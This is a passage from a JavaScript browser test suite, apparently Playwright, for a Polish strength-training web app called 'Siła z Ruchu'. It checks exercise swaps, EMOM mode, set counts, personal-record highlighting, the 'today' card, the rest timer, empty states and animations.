  await p.click('#sheet [data-memom]'); await callsOf(calls, 'setEmom', 3);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Własny trening (30.12): zamiana kompleksu EMOM otwiera „Ustaw nowe ćwiczenie”; tryb, serie i kg zmienia też „⋯”; cofnięcie zamiany przywraca liczby', async () => {
  const D0 = dayRel(0), row = (o, name, x) => Object.assign({ week: 3, day: 'W1', title: 'Własny', date: D0, order: o, name, prio: 'A', sets: 3, reps: '10', pct: null, kg: 40, rpe: '', note: '', extra: null, drop: 0, block: 'SW', own: true, swaps: [], infos: [], parts: [] }, x);
  const W = Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true, swap: 'DOWOLNA' }), sessions: [],
    plan: [row(1, 'Przysiad tylny', { sets: 2, kg: 100 }), row(2, 'Block Power Clean + Power Jerk', { sets: 20, reps: '1+1', kg: 115, mode: 'EMOM' })],
    logs: [{ id: 'robert|1|A|1|1', tydzien: 1, jednostka: 'A', nr_cw: 1, seria: 1, cwiczenie: 'Barbell Shoulder Press', kg: 50, powt: 6, rpe: 8, wykonane: 'TAK', typ: '', data: dayRel(-20), zapisano: '2026-01-01T10:00:00Z' }] });
  const api = b => b.fn === 'getExNames' ? [['Barbell Shoulder Press', '', 'barki']] : null;
  for (const [scheme, simple] of [['light', false], ['dark', false], ['light', true]]) {
    const calls = [], { ctx, p } = await page(calls, false, { scheme, api, data: Object.assign({}, W, { cfg: Object.assign({}, W.cfg, { simple }) }) });
    const shot = async n => { if (process.env.SCREENS === '0') return; fs.mkdirSync(SCREENS, { recursive: true }); await p.evaluate(() => { document.querySelector('#toast').style.display = 'none'; }); await p.screenshot({ path: path.join(SCREENS, `wlasny-tryb-${n}-${simple ? 'prosty' : 'pro'}-${scheme}.png`) }); };
    const C2 = '.card[data-card="2"]', more = async () => { await p.click(C2 + ' [data-more]'); await p.waitForSelector('#sheet [data-memom]'); };
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.emom[data-emom="2"]');
    await more(); await p.click('#sheet [data-swap]'); await p.waitForFunction(() => EXN.list.length > 0);
    await p.fill('#sw-q', 'Barbell Shoulder'); await p.click('#sw-res [data-to="Barbell Shoulder Press"]'); await p.click('#sheet [data-why="Inny powód"]'); await p.click('#sw-ok');
    // okno po zamianie: ciężar z historii nowego ćwiczenia, bez powtórzeń kompleksu
    await p.waitForSelector('#tp-ok');
    assert.deepEqual([await p.inputValue('#tp-sets'), await p.inputValue('#tp-reps'), await p.inputValue('#tp-kg'), await p.textContent('#tp-sl')], ['20', '10', '50', 'Rundy']);
    assert.equal(await p.$('#tp-rpe'), null, 'bez pól trenera');
    assert.equal(await p.$eval('#toast', t => t.offsetHeight), 0, 'komunikat nie zasłania „Zapisz”');
    await shot('1-po-zamianie');
    await p.click('[data-kmode=""]'); assert.equal(await p.textContent('#tp-sl'), 'Serie');
    await p.fill('#tp-sets', '0'); await p.click('#tp-ok'); assert.match(await p.textContent('#tp-err'), /od 1 do 40/);
    await p.fill('#tp-sets', '4'); await p.fill('#tp-reps', '6'); await p.fill('#tp-kg', '52,5'); assert.deepEqual(await a11y(p), []);
    await p.click('#tp-ok'); await p.waitForSelector('#sheet', { state: 'hidden' });
    assert.deepEqual((await callsOf(calls, 'editOwn', 1))[0], { week: 3, day: 'W1', order: 2, sets: '4', reps: '6', kg: '52,5', mode: '' });
    assert.equal(await p.$('.emom[data-emom="2"]'), null); assert.equal(await p.$$eval(C2 + ' .set[data-k="p"]', l => l.length), 4);
    assert.match(await p.textContent(C2), /Zamiast: Block Power Clean/);
    await shot('2-karta');
    // zapisana seria zostaje i pilnuje najmniejszej liczby serii
    const s2 = C2 + ' .set[data-s="2"]'; await p.click(s2 + ' .ok'); await callsOf(calls, 'logSet', 1);
    await more(); assert.match(await p.textContent('#sheet [data-memom]'), /Zrób z tego EMOM/, 'tryb także po zamianie'); assert.deepEqual(await a11y(p), []); await shot('3-wiecej');
    await p.click('#sheet [data-mplan]'); await p.fill('#tp-sets', '1'); await p.click('#tp-ok'); assert.match(await p.textContent('#tp-err'), /zapisaną serię 2/); await p.click('#sheet [data-close]');
    await p.click('[data-unswap="2"]');
    assert.deepEqual((await callsOf(calls, 'editOwn', 2))[1], { week: 3, day: 'W1', order: 2, sets: '20', reps: '1+1', kg: '115', mode: 'EMOM' });
    assert.ok(await p.$('.emom[data-emom="2"]')); assert.deepEqual(p.errors, []);
    await ctx.close();
  }
});

test('Własny trening (30.12): tryb bez zamiany w obie strony, także kompleks i dawna nazwa „EMOM …”; w superserii wyjaśnienie zamiast trybu', async () => {
  const row = (o, name, x) => Object.assign({ week: 3, day: 'W1', title: 'Własny', date: dayRel(0), order: o, name, prio: 'A', sets: 3, reps: '5', pct: null, kg: 40, rpe: '', note: '', extra: null, drop: 0, block: 'SW', own: true, swaps: [], infos: [], parts: [] }, x);
  const calls = [], { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }), sessions: [], logs: [],
    plan: [row(1, 'Power Clean + Power Jerk', { reps: '1+1', mode: 'EMOM' }), row(2, 'EMOM Push Jerk'), row(3, 'Pompki', { circuit: 'A' }), row(4, 'Plank', { circuit: 'A' })] }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.emom[data-emom="1"]');
  const more = o => p.click(`.card[data-card="${o}"] [data-more]`), quick = async (o, re) => { await more(o); assert.match(await p.textContent('#sheet [data-memom]'), re); await p.click('#sheet [data-memom]'); };
  const dlg = async (o, m) => { await more(o); await p.click('#sheet [data-mplan]'); await p.click(`[data-kmode="${m}"]`); await p.click('#tp-ok'); await p.waitForSelector('#sheet', { state: 'hidden' }); };
  await quick(1, /Zwykłe serie/); assert.equal(await p.$('.emom[data-emom="1"]'), null);
  await quick(1, /Zrób z tego EMOM/); assert.ok(await p.$('.emom[data-emom="1"]'));
  await dlg(1, ''); assert.equal(await p.$('.emom[data-emom="1"]'), null);
  await dlg(1, 'EMOM'); assert.ok(await p.$('.emom[data-emom="1"]'));
  await dlg(2, ''); assert.equal(await p.$('.emom[data-emom="2"]'), null); assert.match(await p.textContent('.card[data-card="2"]'), /^\s*Push Jerk/);
  assert.deepEqual((await callsOf(calls, 'editOwn', 3)).map(c => [c.order, c.mode]), [[1, ''], [1, 'EMOM'], [2, '']]);
  await more(3); await p.click('#sheet [data-mplan]'); assert.equal(await p.$('[data-kmode]'), null); assert.match(await p.textContent('#sheet'), /po rozłączeniu superserii/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Własny trening (30.12): mniej serii niż ustawiono na początku', async () => {
  const row = { week: 3, day: 'W1', title: 'Własny', date: dayRel(0), order: 1, name: 'Barbell Shoulder Press', prio: 'A', sets: 4, reps: '5', pct: null, kg: 40, rpe: '', note: '', extra: null, drop: 0, block: 'SW', own: true, swaps: [], infos: [], parts: [] };
  const calls = [], { ctx, p } = await page(calls, false, { data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }), sessions: [], logs: [], plan: [row] }) });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-s="1"]'); await p.click('.set[data-s="1"] .ok'); await callsOf(calls, 'logSet', 1);
  const n = () => p.$$eval('.set[data-k="p"]', l => l.length);
  await p.click('.card [data-more]'); await p.click('#sheet [data-mfix]');
  await p.click('.set[data-s="4"] .fdel'); await p.click('.set[data-s="4"] .fdel'); assert.equal(await n(), 3);
  await p.click('.set[data-s="3"] .fdel'); await p.click('.set[data-s="3"] .fdel'); assert.equal(await n(), 2);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // „− seria”: jedno dotknięcie; wpisane liczby zostają, nie schodzi poniżej zapisanej, dodatkowa znika bez zmiany planu
  for (const scheme of ['light', 'dark']) {
    const calls = [], { ctx, p } = await page(calls, false, { scheme, data: Object.assign({}, PRO, { cfg: Object.assign({}, PRO.cfg, { own: true }), sessions: [], logs: [], plan: [row] }) });
    const n = () => p.$$eval('.set[data-k="p"], .set[data-k="x"]', l => l.length), M = '[data-minus="1"]';
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-s="1"]'); await p.click('.set[data-s="1"] .ok'); await callsOf(calls, 'logSet', 1);
    await p.fill('.set[data-s="2"] .kg', '42,5');
    if (process.env.SCREENS !== '0') { await p.$eval('.adds', e => e.scrollIntoView({ block: 'end' })); await p.evaluate(() => { window.scrollBy(0, 140); document.querySelector('#toast').style.display = 'none'; }); await p.screenshot({ path: path.join(SCREENS, `wlasny-tryb-4-minus-pro-${scheme}.png`) }); }
    assert.deepEqual(await a11y(p), []);
    await p.click('[data-extra="1"]'); assert.equal(await n(), 5); await p.click(M); assert.equal(await n(), 4); assert.equal(calls.filter(c => c.fn === 'editOwn').length, 0);
    await p.click(M); await p.click(M); assert.equal(await n(), 2); assert.equal(await p.inputValue('.set[data-s="2"] .kg'), '42,5');
    assert.deepEqual((await callsOf(calls, 'editOwn', 2)).map(c => c.sets), ['3', '2']);
    await p.click(M); assert.equal(await n(), 1); assert.equal(await p.isDisabled(M), true);
    await p.click('[data-extra="1"]'); assert.ok(await p.$('.set[data-k="x"][data-s="2"]')); assert.equal(await p.isDisabled(M), false);
    assert.deepEqual(p.errors, []); await ctx.close();
  }
  { const { ctx, p } = await page([]); await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); assert.equal(await p.$('[data-minus]'), null, 'plan trenera bez „− seria”'); await ctx.close(); }
});

test('Superserie (28.11): plan trenera nie ma „Połącz z poprzednim” w „⋯”', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.card[data-card="2"] [data-more]');
  assert.equal(await p.$('#sheet [data-mcirc]'), null);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Karta v4: „+ seria (n)” wyszarza się po zużyciu limitu, pusty komentarz schowany do „⋯”, „⋯” i strzałka zwijają i otwierają', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  assert.equal((await p.textContent('[data-extra="1"]')).trim(), '+ seria (1)');
  assert.equal(await p.isDisabled('[data-extra="1"]'), false);
  await p.click('[data-extra="1"]');
  assert.equal(await p.textContent('[data-extra="1"]'), '+ seria (0)');
  assert.equal(await p.isVisible('[data-extra="1"]'), true);                      // zostaje w miejscu, tylko wyszarzony
  assert.equal(await p.isDisabled('[data-extra="1"]'), true);
  await p.click('.set[data-o="1"][data-s="4"] .del'); await p.click('.set[data-o="1"][data-s="4"] .del');
  assert.equal(await p.isDisabled('[data-extra="1"]'), false);
  // przyciski dodawania w jednym rzędzie, tekst w jednej linii
  const tops = await p.$$eval('.card[data-card="1"] .adds .ghost:not([hidden])', b => b.map(x => [Math.round(x.getBoundingClientRect().top), Math.round(x.getBoundingClientRect().height)]));
  assert.equal(new Set(tops.map(t => t[0])).size, 1); assert.ok(tops.every(t => t[1] === 44));
  // komentarz: pusty niewidoczny, „⋯” → Komentarz otwiera okno z polem
  assert.equal(await p.isHidden('.card[data-card="1"] .exn'), true);
  await p.click('[data-more="1"]'); await p.click('#sheet [data-mnote]');
  assert.equal(await p.evaluate(() => document.activeElement.id), 'nt');
  await p.click('#sheet [data-close]');
  // strzałka w kolumnie ikon zwija kartę tak samo jak nazwa
  await p.click('.card[data-card="1"] .fold-c');
  assert.equal(await p.getAttribute('.card[data-card="1"] .fold-c', 'aria-expanded'), 'false');
  await p.click('.card[data-card="1"] .fold-b');
  assert.equal(await p.getAttribute('.card[data-card="1"] .fold-b', 'aria-expanded'), 'true');
  // v39: etykieta priorytetu bez własnego rzędu: otwarta karta = na początku recepty, zwinięta = w linii z wynikiem
  assert.equal(await p.isHidden('.card[data-card="1"] .ft .badge'), true);
  assert.match((await p.textContent('.card[data-card="1"] .rx')).trim(), /^główne/);
  await p.click('.card[data-card="1"] .fold-c');
  const ys = await p.$eval('.card[data-card="1"] .ft', f => [f.querySelector('.badge'), f.querySelector('.fsum')].map(e => { const r = e.getBoundingClientRect(); return Math.round(r.top + r.height / 2); }));
  assert.ok(Math.abs(ys[0] - ys[1]) <= 3, 'etykieta i wynik w jednej linii: ' + ys);
  assert.equal(await p.isHidden('.card[data-card="1"] .rx'), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Rekord po zamknięciu ćwiczenia (nie między seriami): pasek pod najlepszą serią ćwiczenia głównego (PRO z liczbami, PROSTY bez), znika po cofnięciu', async () => {
  const N = 'Wyciskanie sztangi na ławce płaskiej';
  const R = (w, d, o, name, x) => Object.assign({ week: w, day: 'T1', title: 'FBW A', date: d, order: o, name, prio: 'A', sets: 3, reps: '6', pct: null, kg: 50, rpe: 8, note: '', extra: null, drop: 0 }, x || {});
  const G = (o, name, s, kg) => ({ id: `robert|1|T1|${o}|${s}`, zapisano: '2026-11-08T17:00:00.000Z', cwiczenie: name, tydzien: 1, jednostka: 'T1', data: '2026-11-08', nr_cw: o, seria: s, kg, powt: 8, rpe: 8, wykonane: 'TAK', typ: '' });
  const mk = simple => ({ cfg: { name: 'Robert', pain: false, simple, extra: 1 },
    plan: [R(1, '2026-11-08', 1, N), R(1, '2026-11-08', 2, 'Uginanie ramion', { prio: 'B', kg: 10 }),
      R(2, '2026-11-15', 1, N, { kg: 52.5 }), R(2, '2026-11-15', 2, 'Uginanie ramion', { prio: 'B', kg: 12.5 })],
    logs: [G(1, N, 1, 50), G(2, 'Uginanie ramion', 1, 10)], sessions: [{ id: 'robert|1|T1', tydzien: 1, jednostka: 'T1', data: '2026-11-08', czas_min: 50 }] });
  const row = (o, s) => `.set[data-o="${o}"][data-s="${s}"]`;
  // PRO
  let calls = [], { ctx, p } = await page(calls, false, { data: mk(false) });
  await p.goto(base + '?k=k0123456789a'); await p.waitForSelector(row(1, 1));
  await p.fill(row(1, 1) + ' .reps', '8'); await light(p, row(1, 1), 'S');
  assert.equal(await p.$('.rec'), null);                                                          // między seriami bez paska
  await p.fill(row(2, 1) + ' .reps', '8'); await light(p, row(2, 1), 'S'); await p.waitForSelector('.rec');   // przejście do następnego ćwiczenia = zamknięte
  assert.match((await p.textContent('.rec')).replace(/\s+/g, ' '), / Rekord.*szacowane maks\. 70 kg · było 66,7/);
  assert.ok(await p.$eval(row(1, 1), r => r.classList.contains('isrec') && r.nextElementSibling.classList.contains('rec')));
  const ls = calls.filter(c => c.fn === 'logSet' && c.args[0].order === 1).pop().args[0];
  assert.deepEqual([ls.kg, ls.reps, ls.rpe, ls.done, ls.typ], [52.5, 8, 8, true, '']);          // zapis serii bez zmian
  await p.screenshot({ path: path.join(SCREENS, 'rekord-pro-jasny.png') });
  // lepsza seria 2 → pasek przechodzi pod nią (jeden na ćwiczenie)
  await p.fill(row(1, 2) + ' .kg', '55'); await p.fill(row(1, 2) + ' .reps', '8'); await light(p, row(1, 2), 'S');
  await p.waitForFunction(() => /73,3/.test((document.querySelector('.rec') || {}).textContent || ''));
  assert.equal(await p.$$eval('.rec', x => x.length), 1);
  assert.ok(await p.$eval(row(1, 2), r => r.nextElementSibling.classList.contains('rec')));
  // seria 2 nieudana → rekord wraca pod serię 1; obie cofnięte → brak paska
  await p.click(row(1, 2) + ' .ok'); await p.waitForFunction(() => /70 kg/.test((document.querySelector('.rec') || {}).textContent || ''));
  await p.click(row(1, 1) + ' .ok'); await p.click(row(1, 1) + ' .ok'); await p.waitForFunction(() => !document.querySelector('.rec'));
  // ćwiczenie uzupełniające (B): bez paska mimo lepszego wyniku
  await p.fill(row(2, 1) + ' .reps', '8'); await light(p, row(2, 1), 'S'); await p.waitForTimeout(100);
  assert.equal(await p.$('.rec'), null);
  // bez RPE seria liczy się jak RPE 10: 55 × 8 = 69,7 > 66,7 → rekord; po wszystkich seriach karta się zwija i w wyniku jest „★ rekord”
  await p.fill(row(1, 1) + ' .kg', '55'); await p.fill(row(1, 1) + ' .reps', '8');
  await p.click(row(1, 1) + ' .ok'); await p.waitForSelector('.rec');
  assert.match((await p.textContent('.rec')).replace(/\s+/g, ' '), /szacowane maks\. 69,7 kg · było 66,7/);
  assert.equal(calls.filter(c => c.fn === 'logSet').pop().args[0].rpe, '');                       // arkusz dalej dostaje puste RPE
  await p.click(row(1, 2) + ' .ok'); await p.click(row(1, 2) + ' .ok'); await p.click(row(1, 3) + ' .ok');   // seria 2 nieudana, 3 zrobiona
  await p.waitForSelector('.card[data-card="1"].fold');
  assert.match(await p.textContent('.card[data-card="1"] .fsum'), / · {2}rekord$/);
  assert.doesNotMatch(await p.textContent('.card[data-card="2"] .fsum'), /rekord/);
  assert.deepEqual(p.errors, []);
  await ctx.close();
  // PROSTY, ciemny: bez liczb; pasek jest też po ponownym otwarciu (z kolejki / pamięci telefonu)
  calls = []; ({ ctx, p } = await page(calls, false, { data: mk(true), scheme: 'dark' }));
  await p.goto(base + '?k=k0123456789a'); await p.waitForSelector(row(1, 1));
  await p.fill(row(1, 1) + ' .reps', '8'); await light(p, row(1, 1), 'S');
  assert.equal(await p.$('.rec'), null);
  await light(p, row(2, 1), 'S'); await p.waitForSelector('.rec');
  assert.equal(await p.textContent(row(1, 1) + ' .ef b'), 'Średnio');                          // PROSTY: słowo zamiast liczby
  assert.equal(calls.filter(c => c.fn === 'logSet').pop().args[0].rpe, 8);
  assert.match(await p.textContent('.rec'), /Najlepszy wynik w tym ćwiczeniu/);
  assert.doesNotMatch(await p.textContent('.rec'), /\d/);
  await p.screenshot({ path: path.join(SCREENS, 'rekord-prosty-ciemny.png') });
  await p.click('[data-warm="1"]'); await p.waitForTimeout(100);                               // nowy wiersz nie rozdziela serii i paska
  assert.ok(await p.$eval(row(1, 1), r => r.nextElementSibling.classList.contains('rec')));
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

// v45 (plan v4 PR 5): karta „dziś” nad paskiem tygodnia
for (const scheme of ['light', 'dark']) test('Karta „dziś” (' + scheme + '): przed startem ćwiczenia / serie / minuty i „Zacznij”, w trakcie postęp i „Dalej”, po seriach „Zakończ”, po zapisie jednostki znika', async () => {
  const d = new Date(), iso = d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0');
  const data = Object.assign({}, DATA, { plan: DATA.plan.map(r => Object.assign({}, r, { date: iso })) });
  const { ctx, p } = await page([], false, { data, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#today:not([hidden])');
  const txt = async s => (await p.textContent(s)).replace(/\s+/g, ' ').trim();
  assert.match(await txt('#today .td-e'), /^Dziś · /);
  assert.equal(await txt('#today .td-t'), 'FBW A');
  assert.equal(await txt('#today .td-s'), '2 ćwiczenia · 5 serii · ok. 15 min');     // 5 serii A × (45 s + 2:00) ≈ 14 min → do 5 min
  assert.equal(await txt('#td-go'), 'Zacznij');
  assert.equal(await p.$('#today .td-pb'), null);
  assert.equal(await p.$('#main .wk .wk-hint'), null);                              // pasek tygodnia na Treningu bez podpowiedzi
  assert.ok((await p.$eval('#td-go', b => b.getBoundingClientRect().height)) >= 44);
  assert.ok(await p.$eval('#today', t => t.nextElementSibling.nextElementSibling.classList.contains('wk')));   // między nimi #wkm (schowana linia z punktu 9)
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `dzis-${scheme}.png`) }); }
  // „Zacznij” przewija do pierwszego niezrobionego ćwiczenia
  await p.click('#td-go');
  await p.waitForFunction(() => { const r = document.querySelector('.card[data-card="1"]').getBoundingClientRect(); return window.scrollY > 0 && r.top < 200; });
  // w trakcie: wszystkie serie pierwszego ćwiczenia → postęp i następne
  for (const s of [1, 2, 3]) await p.click(`.set[data-o="1"][data-s="${s}"] .ok`);
  await p.waitForFunction(() => /Zrobione 3 z 5/.test(document.querySelector('#today').textContent));
  await p.waitForSelector('.card[data-card="1"].fold');                             // zrobione ćwiczenie zwija się samo (z opóźnieniem)
  // punkt 9 v80: od 1. serii karta „dziś”, pasek tygodnia i baner = jedna linia #wkm; ▾ rozwija do końca jednostki
  assert.ok(await p.$eval('#main', m => m.classList.contains('slim')));
  assert.ok(await p.isVisible('#wkm')); assert.ok(!(await p.isVisible('#today'))); assert.ok(!(await p.isVisible('#main .wk')));
  assert.match(await txt('#wkm .mut'), /ok\. 5 min$/);
  assert.ok((await p.$eval('#wkm-x', b => b.getBoundingClientRect().height)) >= 44);
  if (process.env.SCREENS !== '0') { await p.evaluate(() => { window.scrollTo(0, 0); document.querySelector('#toast').style.display = 'none'; }); await p.waitForTimeout(300); await p.screenshot({ path: path.join(SCREENS, `dzis-linia-${scheme}.png`) }); }
  await p.click('#wkm-x');
  assert.ok(await p.isVisible('#today')); assert.ok(await p.isVisible('#main .wk')); assert.ok(!(await p.isVisible('#wkm')));
  await p.evaluate(() => document.querySelector('#toast').style.display = '');
  assert.equal(await txt('#today .td-s'), 'Zrobione 3 z 5 serii · zostało ok. 5 min');
  assert.equal(await txt('#today .td-n'), 'Następne: Zarzut i podrzut');
  assert.equal(await p.getAttribute('#today .td-pb', 'aria-valuenow'), '3');
  assert.equal(await txt('#td-go'), 'Dalej');
  if (process.env.SCREENS !== '0') { await p.evaluate(() => { window.scrollTo(0, 0); document.querySelector('#toast').style.display = 'none'; }); await p.waitForTimeout(300); await p.screenshot({ path: path.join(SCREENS, `dzis-w-trakcie-${scheme}.png`) }); }
  // „Dalej” otwiera zwinięte ćwiczenie i przewija do niego
  await p.click('.card[data-card="2"] .fold-c');
  await p.emulateMedia({ reducedMotion: 'reduce', colorScheme: scheme });           // bez płynnego przewijania: skok od razu
  await p.evaluate(() => window.scrollTo(0, 0)); await p.click('#td-go');
  assert.equal(await p.getAttribute('.card[data-card="2"] .fold-c', 'aria-expanded'), 'true');
  await p.click('.card[data-card="1"] .fold-c');                                    // zrobione ćwiczenie zwinęło się samo: otwórz
  // cofnięcie serii zmniejsza postęp
  await p.click('.set[data-o="1"][data-s="3"] .ok'); await p.click('.set[data-o="1"][data-s="3"] .ok');
  await p.waitForFunction(() => /Zrobione 2 z 5/.test(document.querySelector('#today').textContent));
  assert.equal(await txt('#today .td-n'), 'Następne: Wyciskanie sztangi na ławce płaskiej');
  assert.ok(!(await p.$eval('#main', m => m.classList.contains('slim'))));          // rozwinięte zostaje do końca jednostki
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Karta „dziś”: jednostka z innego dnia = „Zaległy”, po zapisaniu jednostki karty nie ma', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#today:not([hidden])');
  assert.equal((await p.textContent('#today .td-e')).trim(), 'Zaległy · wt 06.10');
  await ctx.close();
  const done = Object.assign({}, DATA, { sessions: [{ id: 'robert|1|T1', tydzien: 1, jednostka: 'T1', start: '2026-10-06T10:00:00.000Z' }] });
  const t2 = await page([], false, { data: done });
  await t2.p.goto(base + '?k=kabc'); await t2.p.waitForSelector('.set[data-o="1"]');
  assert.equal(await t2.p.$('#today'), null);
  await t2.ctx.close();
});

// Plan v4 PR 6: timer z grubym paskiem u góry i czerwoną końcówką, puste stany jako karty, ruch przy zwijaniu i ✓
test('Timer przerwy: pasek na górnej krawędzi, ostatnie 10 s na czerwono z „Zaraz koniec”, +15 cofa', async () => {
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForSelector('#rest:not([hidden])');
  const g = await p.evaluate(() => { const r = document.querySelector('#rest').getBoundingClientRect(), b = document.querySelector('.rbar').getBoundingClientRect(); return [Math.round(b.top - r.top), Math.round(b.height), Math.round(b.width - r.width)]; });
  assert.deepEqual(g, [0, 8, 0]);                                              // pasek: sama góra, 8 px, cała szerokość
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');
  assert.equal(await p.$eval('#rest', e => e.classList.contains('end')), false);
  const amber = await p.$eval('#rtime', e => getComputedStyle(e).color);
  await p.evaluate(() => { REST.end = Date.now() + 8400; restTick(); });       // zostało 8 s
  assert.equal(await p.$eval('#rest', e => e.classList.contains('end')), true);
  assert.equal(await p.textContent('#rlbl'), 'Zaraz koniec');
  assert.notEqual(await p.$eval('#rtime', e => getComputedStyle(e).color), amber);
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.$eval('#toast', e => e.style.display = 'none'); await p.screenshot({ path: path.join(SCREENS, 'przerwa-koniec.png'), clip: { x: 0, y: 844 - 170, width: 390, height: 170 } }); }
  await p.click('#rest [data-r="15"]');                                        // +15 s → znów zwykła przerwa
  assert.equal(await p.$eval('#rest', e => e.classList.contains('end')), false);
  assert.equal(await p.textContent('#rlbl'), 'Przerwa');
  await p.click('#rest [data-r="0"]');
  assert.equal(await p.$eval('#rest', e => e.classList.contains('end')), false);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Puste stany: karta z ikoną i przyciskiem (brak planu → ponowne sprawdzenie, Postęp → przejście do treningu, Trener)', async () => {
  const calls = [];
  const none = { cfg: Object.assign({}, DATA.cfg, { own: false }), plan: [], logs: [], sessions: [] };
  const { ctx, p } = await page(calls, false, { data: none });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#main .es');
  assert.equal(await p.$$eval('#main .es svg, #main .es .cn, #main .es .sub, #main #es-again', e => e.length), 4);
  const n0 = calls.filter(c => c.fn === 'getData').length;
  await p.click('#es-again'); await p.waitForFunction(() => /Planu jeszcze nie ma/.test(document.querySelector('#toast').textContent));
  assert.equal(calls.filter(c => c.fn === 'getData').length, n0 + 1);          // przycisk naprawdę pyta serwer
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'pusty-plan.png') }); }
  await ctx.close();
  for (const scheme of ['light', 'dark']) {
    const t = await page([], false, { scheme });
    await t.p.goto(base + '?k=kabc'); await t.p.waitForSelector('.set[data-o="1"]');
    await t.p.click('#nav [data-tab="postep"]');
    for (const [k, re] of [['sila', /Tu będzie Twoja siła/], ['obj', /Tu zobaczysz, ile pracy za Tobą/], ['dys', /Tu będzie Twoja dyspozycja/]]) {
      await t.p.click(`[data-pt="${k}"]`); await t.p.waitForSelector('#postep .es');
      assert.match(await t.p.textContent('#postep .es'), re);
      assert.ok(await t.p.$eval('#postep .es .btn', b => b.getBoundingClientRect().height) >= 44);
    }
    if (process.env.SCREENS !== '0') await t.p.screenshot({ path: path.join(SCREENS, `pusty-postep-${scheme}.png`) });
    await t.p.click('#postep .es [data-go="dysp"]');
    assert.equal(await t.p.isVisible('#dysp'), true);
    await t.p.click('#nav [data-tab="postep"]'); await t.p.click('[data-pt="sila"]'); await t.p.click('#postep .es [data-go="trening"]');
    assert.equal(await t.p.isVisible('.set[data-o="1"]'), true);
    await t.p.click('#nav [data-tab="trener"]'); await t.p.waitForSelector('#trener .es');
    assert.match(await t.p.textContent('#trener .es'), /Jeszcze bez komentarzy/);
    await t.p.click('#trener .es [data-help="film"]');                         // pusty stan uczy: „Jak nagrać film” = temat w Pomocy
    await t.p.waitForSelector('#sheet-in [data-hp="film"][open]');
    await t.p.evaluate(() => closeSheet());
    assert.deepEqual(t.p.errors, []);
    await t.ctx.close();
  }
});

test('Ruch: karta zwija się płynnie (stan od razu, wysokość w 0,2 s), ✓ dostaje krótki ruch; przy ograniczeniu ruchu nic się nie animuje', async () => {
  const run = async motion => {
    const { ctx, p } = await page([], false, { motion });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
    const card = '.card[data-card="1"]';
    assert.equal(await p.$eval(card, c => c.classList.contains('folding')), false);   // pierwsze rysowanie bez animacji
    const h0 = await p.$eval(card, c => c.offsetHeight);
    const r = await p.evaluate(() => { const c = document.querySelector('.card[data-card="1"]'); c.querySelector('[data-fold]').click();
      return [c.classList.contains('fold'), c.classList.contains('folding'), c.getAnimations().length, Math.round(c.getBoundingClientRect().height)]; });
    assert.equal(r[0], true);                                                  // zwinięta od razu, niezależnie od animacji
    if (motion) { assert.equal(r[1], true); assert.equal(r[2], 1); assert.equal(r[3], h0); }   // start animacji z pełnej wysokości
    else { assert.equal(r[1], false); assert.equal(r[2], 0); assert.ok(r[3] < h0); }
    await p.waitForFunction(() => !document.querySelector('.card[data-card="1"]').classList.contains('folding'));
    const h1 = await p.$eval(card, c => c.offsetHeight); assert.ok(h1 < h0);
    await p.click(card + ' [data-fold]');
    await p.waitForFunction(() => !document.querySelector('.card[data-card="1"]').classList.contains('folding'));
    assert.equal(await p.$eval(card, c => c.offsetHeight), h0);                // po rozwinięciu ta sama wysokość, bez resztek stylu
    assert.equal(await p.$eval(card, c => c.style.height), '');
    await p.click('.set[data-o="1"][data-s="1"] .ok');
    assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => b.classList.contains('pop')), true);
    assert.equal(await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => getComputedStyle(b).animationName), motion ? 'pop' : 'none');
    assert.deepEqual(p.errors, []);
    await ctx.close();
  };
  await run(true); await run(false);
});

test('Marka „Siła z Ruchu”: nazwa pod ikoną na ekranie głównym, w karcie przeglądarki i w nagłówku przed wczytaniem planu', async () => {
  const man = JSON.parse(fs.readFileSync(path.join(WEB, 'manifest.json'), 'utf8'));
  assert.deepEqual([man.name, man.short_name], ['Siła z Ruchu', 'Siła z Ruchu']);
  assert.ok(man.short_name.length <= 12);                                      // dłuższą nazwę Android ucina pod ikoną
  assert.equal(man.id, './');                                                  // ta sama aplikacja co dotąd: telefon ją odświeży, a nie zainstaluje drugiej obok
  const { ctx, p } = await page([]);
  await p.goto(base); await p.waitForSelector('#key-in');                      // bez klucza: nagłówek z samą marką
